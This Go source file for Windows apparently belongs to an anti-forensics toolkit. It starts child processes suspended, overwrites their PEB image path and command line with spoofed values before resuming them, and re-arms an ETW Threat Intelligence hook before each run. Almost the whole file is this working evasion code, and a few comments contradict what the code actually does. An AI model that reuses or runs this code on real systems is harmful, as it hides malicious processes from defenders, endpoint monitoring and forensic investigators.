//go:build windows

package antiforensics

import (
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"os"
	"runtime"
	"syscall"
	"time"
	"unsafe"

	xwindows "golang.org/x/sys/windows"
)

var (
	procCreateProcessW       = kernel32.NewProc("CreateProcessW")
	procResumeThread         = kernel32.NewProc("ResumeThread")
	procWaitForSingleObject  = kernel32.NewProc("WaitForSingleObject")
	procGetExitCodeProcess   = kernel32.NewProc("GetExitCodeProcess")
	procTerminateProcess     = kernel32.NewProc("TerminateProcess")
	procReadProcessMemory    = kernel32.NewProc("ReadProcessMemory")
	procWriteProcessMemory   = kernel32.NewProc("WriteProcessMemory")
	procVirtualAllocEx       = kernel32.NewProc("VirtualAllocEx")
	procCreateThread         = kernel32.NewProc("CreateThread")
	procLoadLibraryA         = kernel32.NewProc("LoadLibraryA")
	procGetProcAddress       = kernel32.NewProc("GetProcAddress")
	ntProcQueryInfoProcess   = ntdll.NewProc("NtQueryInformationProcess")
)

const (
	processBasicInformation = 0
	createSuspended         = 0x00000004
	createUnicodeEnv        = 0x00000400
	createNoWindow          = 0x08000000
	startfUseStdHandles     = 0x00000100
	stillActive             = 0x00000102
)

type startupInfoW struct {
	Cb            uint32
	Reserved      *uint16
	Desktop       *uint16
	Title         *uint16
	X             uint32
	Y             uint32
	XSize         uint32
	YSize         uint32
	XCountChars   uint32
	YCountChars   uint32
	FillAttribute uint32
	Flags         uint32
	ShowWindow    uint16
	CbReserved2   uint16
	Reserved2     *byte
	StdInput      syscall.Handle
	StdOutput     syscall.Handle
	StdErr        syscall.Handle
}

type processInfoW struct {
	Process   syscall.Handle
	Thread    syscall.Handle
	ProcessID uint32
	ThreadID  uint32
}

// processBasicInformation64 matches PROCESS_BASIC_INFORMATION on amd64.
type processBasicInformation64 struct {
	ExitStatus                   uintptr
	PebBaseAddress               uintptr
	AffinityMask                 uintptr
	BasePriority                 uintptr
	UniqueProcessID              uintptr
	InheritedFromUniqueProcessID uintptr
}

type unicodeString struct {
	Length        uint16
	MaximumLength uint16
	_             uint32
	Buffer        uintptr
}

func readProcessMemory(h syscall.Handle, addr uintptr, dst []byte) error {
	if len(dst) == 0 {
		return nil
	}
	var n uintptr
	ret, _, err := procReadProcessMemory.Call(uintptr(h), addr, uintptr(unsafe.Pointer(&dst[0])), uintptr(len(dst)), uintptr(unsafe.Pointer(&n)))
	if ret == 0 || n != uintptr(len(dst)) {
		return fmt.Errorf("ReadProcessMemory(0x%x, %d): %v (read %d)", addr, len(dst), err, n)
	}
	return nil
}

func writeProcessMemory(h syscall.Handle, addr uintptr, src []byte) error {
	if len(src) == 0 {
		return nil
	}
	var n uintptr
	ret, _, err := procWriteProcessMemory.Call(uintptr(h), addr, uintptr(unsafe.Pointer(&src[0])), uintptr(len(src)), uintptr(unsafe.Pointer(&n)))
	if ret == 0 || n != uintptr(len(src)) {
		return fmt.Errorf("WriteProcessMemory(0x%x, %d): %v (written %d)", addr, len(src), err, n)
	}
	return nil
}

func writeProcessUintptr(h syscall.Handle, addr, value uintptr) error {
	var b [8]byte
	if unsafe.Sizeof(uintptr(0)) == 4 {
		binary.LittleEndian.PutUint32(b[:4], uint32(value))
		return writeProcessMemory(h, addr, b[:4])
	}
	binary.LittleEndian.PutUint64(b[:], uint64(value))
	return writeProcessMemory(h, addr, b[:])
}

func readProcessUintptr(h syscall.Handle, addr uintptr) (uintptr, error) {
	n := int(unsafe.Sizeof(uintptr(0)))
	b := make([]byte, n)
	if err := readProcessMemory(h, addr, b); err != nil {
		return 0, err
	}
	if n == 4 {
		return uintptr(binary.LittleEndian.Uint32(b)), nil
	}
	return uintptr(binary.LittleEndian.Uint64(b)), nil
}

// pebAddress returns the PEB address of the process identified by h.
func pebAddress(h syscall.Handle) (uintptr, error) {
	if runtime.GOARCH != "amd64" {
		return 0, fmt.Errorf("PEB offsets are implemented for amd64 only (got %s)", runtime.GOARCH)
	}
	var pbi processBasicInformation64
	var retLen uint32
	status, _, _ := ntProcQueryInfoProcess.Call(uintptr(h), processBasicInformation,
		uintptr(unsafe.Pointer(&pbi)), unsafe.Sizeof(pbi), uintptr(unsafe.Pointer(&retLen)))
	if status != 0 {
		return 0, fmt.Errorf("NtQueryInformationProcess(ProcessBasicInformation) failed: NTSTATUS 0x%x", status)
	}
	if pbi.PebBaseAddress == 0 {
		return 0, fmt.Errorf("PEB address is zero")
	}
	return pbi.PebBaseAddress, nil
}

// writeRemoteUnicodeString allocates a fresh UTF-16 buffer in the target
// process and rewrites the UNICODE_STRING at fieldAddr to point at it.
func writeRemoteUnicodeString(h syscall.Handle, fieldAddr uintptr, value string) error {
	if value == "" {
		return nil
	}
	utf16, err := syscall.UTF16FromString(value)
	if err != nil {
		return err
	}
	size := uintptr(len(utf16) * 2)
	buf := make([]byte, size)
	for i, u := range utf16 {
		binary.LittleEndian.PutUint16(buf[i*2:], u)
	}

	// Preferred path: overwrite the existing UNICODE_STRING buffer in place
	// when it is large enough. The loader/runtime already owns that memory,
	// so no new allocation is needed and no pointer has to change.
	var cur unicodeString
	rawCur := unsafe.Slice((*byte)(unsafe.Pointer(&cur)), int(unsafe.Sizeof(cur)))
	if err := readProcessMemory(h, fieldAddr, rawCur); err == nil {
		if cur.Buffer != 0 && uintptr(cur.MaximumLength) >= size {
			if err := writeProcessMemory(h, cur.Buffer, buf); err != nil {
				return err
			}
			cur.Length = uint16(size - 2)
			cur.MaximumLength = uint16(size)
			raw := unsafe.Slice((*byte)(unsafe.Pointer(&cur)), int(unsafe.Sizeof(cur)))
			return writeProcessMemory(h, fieldAddr, raw)
		}
	}

	// The new value does not fit in the existing buffer. Allocating a fresh
	// buffer outside RTL_USER_PROCESS_PARAMETERS was observed to crash the
	// suspended child during loader initialization, so refuse instead.
	return fmt.Errorf("new value needs %d bytes but existing UNICODE_STRING buffer is %d bytes; shorten the spoofed value", size, cur.MaximumLength)
}

// spoofPEBInProcess rewrites PEB->ProcessParameters->ImagePathName (x64
// offset 0x60) and CommandLine (0x70) in the target process. The target must
// already exist; for a child created with CREATE_SUSPENDED this runs before
// ResumeThread, so the child never observes its original values.
func spoofPEBInProcess(h syscall.Handle, fakeImage, fakeCmdline string) error {
	if fakeImage == "" && fakeCmdline == "" {
		return nil
	}
	peb, err := pebAddress(h)
	if err != nil {
		return err
	}
	// amd64 PEB: +0x20 ProcessParameters. (The x86 offset 0x10 is not used.)
	params, err := readProcessUintptr(h, peb+0x20)
	if err != nil {
		return fmt.Errorf("read PEB.ProcessParameters: %w", err)
	}
	if params == 0 {
		return fmt.Errorf("ProcessParameters is NULL")
	}
	if fakeImage != "" {
		if err := writeRemoteUnicodeString(h, params+0x60, fakeImage); err != nil {
			return fmt.Errorf("ImagePathName: %w", err)
		}
	}
	if fakeCmdline != "" {
		if err := writeRemoteUnicodeString(h, params+0x70, fakeCmdline); err != nil {
			return fmt.Errorf("CommandLine: %w", err)
		}
	}
	return nil
}

// SpoofPEB rewrites the current process's ImagePathName and CommandLine.
// This affects only the calling process; Session.Wrap/Run applies the same
// rewrite to each suspended child before it starts.
func SpoofPEB(fakeImage, fakeCmdline string) Result {
	r := Result{Technique: "PEB", Mode: "self"}
	h, _, _ := procGetCurrentProcess.Call()
	if err := spoofPEBInProcess(syscall.Handle(h), fakeImage, fakeCmdline); err != nil {
		r.Detail = err.Error()
		return r
	}
	r.Applied = true
	r.Detail = fmt.Sprintf("PEB rewritten: ImagePathName=%q CommandLine=%q", fakeImage, fakeCmdline)
	r.Observable = "PEB->ProcessParameters ImagePathName/CommandLine point to new buffers; original UNICODE_STRING buffers still allocated"
	return r
}

// buildEnvBlock converts KEY=VALUE pairs into a double-NUL-terminated UTF-16
// environment block.
func buildEnvBlock(env []string) *uint16 {
	if len(env) == 0 {
		return nil
	}
	var block []uint16
	for _, kv := range env {
		u, err := syscall.UTF16FromString(kv)
		if err != nil {
			continue
		}
		block = append(block, u...)
	}
	block = append(block, 0)
	return &block[0]
}

// run starts the target with CreateProcessW(CREATE_SUSPENDED), rewrites the
// child's PEB while it is still suspended, then resumes it and captures
// stdout/stderr. ETW mode 3 is re-armed before every run because the hook is
// one-shot and a previous non-matching event may have self-restored it.
func (s *Session) run(ctx context.Context, exe string, args []string, opts RunOptions) (stdout, stderr []byte, code int, err error) {
	provider := s.cfg.ThreatIntelProvider
	if provider == 0 {
		provider = ThreatIntelligenceProviderData1
	}
	if er := EnsureETWMode3(provider); !er.Applied {
		return nil, nil, -1, fmt.Errorf("etw mode3 re-arm before run: %s", er.Detail)
	}

	appName, err := syscall.UTF16PtrFromString(exe)
	if err != nil {
		return nil, nil, -1, err
	}
	cmdline := syscall.EscapeArg(exe)
	for _, a := range args {
		cmdline += " " + syscall.EscapeArg(a)
	}
	cmdPtr, err := syscall.UTF16PtrFromString(cmdline)
	if err != nil {
		return nil, nil, -1, err
	}

	// Pipes for stdout/stderr. The write ends are inherited by the child.
	outR, outW, err := os.Pipe()
	if err != nil {
		return nil, nil, -1, err
	}
	errR, errW, err := os.Pipe()
	if err != nil {
		outR.Close()
		outW.Close()
		return nil, nil, -1, err
	}
	defer outR.Close()
	defer errR.Close()
	nul, err := os.OpenFile("NUL", os.O_RDWR, 0)
	if err != nil {
		outR.Close()
		outW.Close()
		errR.Close()
		errW.Close()
		return nil, nil, -1, err
	}
	defer nul.Close()
	for _, f := range []*os.File{outW, errW, nul} {
		_ = xwindows.SetHandleInformation(xwindows.Handle(f.Fd()), xwindows.HANDLE_FLAG_INHERIT, xwindows.HANDLE_FLAG_INHERIT)
	}

	si := startupInfoW{
		Cb:        uint32(unsafe.Sizeof(startupInfoW{})),
		Flags:     startfUseStdHandles,
		StdInput:  syscall.Handle(nul.Fd()),
		StdOutput: syscall.Handle(outW.Fd()),
		StdErr:    syscall.Handle(errW.Fd()),
	}
	var pi processInfoW
	var envPtr uintptr
	if len(opts.Env) > 0 {
		envPtr = uintptr(unsafe.Pointer(buildEnvBlock(opts.Env)))
	}
	var dirPtr *uint16
	if opts.Dir != "" {
		dirPtr, _ = syscall.UTF16PtrFromString(opts.Dir)
	}

	ret, _, cerr := procCreateProcessW.Call(
		uintptr(unsafe.Pointer(appName)),
		uintptr(unsafe.Pointer(cmdPtr)),
		0, 0,
		1, // inherit handles
		createSuspended|createUnicodeEnv|createNoWindow,
		envPtr,
		uintptr(unsafe.Pointer(dirPtr)),
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	// The parent must not keep the write ends open or readers never see EOF.
	outW.Close()
	errW.Close()
	if ret == 0 {
		outR.Close()
		errR.Close()
		return nil, nil, -1, fmt.Errorf("CreateProcessW(%s): %v", exe, cerr)
	}
	defer syscall.CloseHandle(pi.Process)
	defer syscall.CloseHandle(pi.Thread)

	// Read stdout/stderr concurrently while the child runs.
	type readResult struct {
		data []byte
		err  error
	}
	outCh := make(chan readResult, 1)
	errCh := make(chan readResult, 1)
	go func() { b, e := io.ReadAll(outR); outCh <- readResult{b, e} }()
	go func() { b, e := io.ReadAll(errR); errCh <- readResult{b, e} }()

	spoofImage := opts.SpoofImage
	if spoofImage == "" {
		spoofImage = s.cfg.SpoofImage
	}
	spoofCmd := opts.SpoofCmdline
	if spoofCmd == "" {
		spoofCmd = s.cfg.SpoofCmdline
	}
	if spoofImage != "" || spoofCmd != "" {
		if serr := spoofPEBInProcess(pi.Process, spoofImage, spoofCmd); serr != nil {
			procTerminateProcess.Call(uintptr(pi.Process), 1)
			return nil, nil, -1, fmt.Errorf("spoof child PEB: %w", serr)
		}
	}

	if r, _, rerr := procResumeThread.Call(uintptr(pi.Thread)); r == 0xFFFFFFFF {
		procTerminateProcess.Call(uintptr(pi.Process), 1)
		return nil, nil, -1, fmt.Errorf("ResumeThread: %v", rerr)
	}

	// Wait for exit or context cancellation.
	waitDone := make(chan struct{})
	go func() {
		procWaitForSingleObject.Call(uintptr(pi.Process), 0xFFFFFFFF)
		close(waitDone)
	}()
	select {
	case <-waitDone:
	case <-ctx.Done():
		procTerminateProcess.Call(uintptr(pi.Process), 1)
		<-waitDone
	}

	var exitCode uint32
	procGetExitCodeProcess.Call(uintptr(pi.Process), uintptr(unsafe.Pointer(&exitCode)))
	outRes := <-outCh
	errRes := <-errCh
	return outRes.data, errRes.data, int(exitCode), nil
}

// waitTimeout is kept for callers that want a bounded wait on a handle.
func waitTimeout(h syscall.Handle, d time.Duration) bool {
	r, _, _ := procWaitForSingleObject.Call(uintptr(h), uintptr(d.Milliseconds()))
	return uint32(r) != stillActive
}
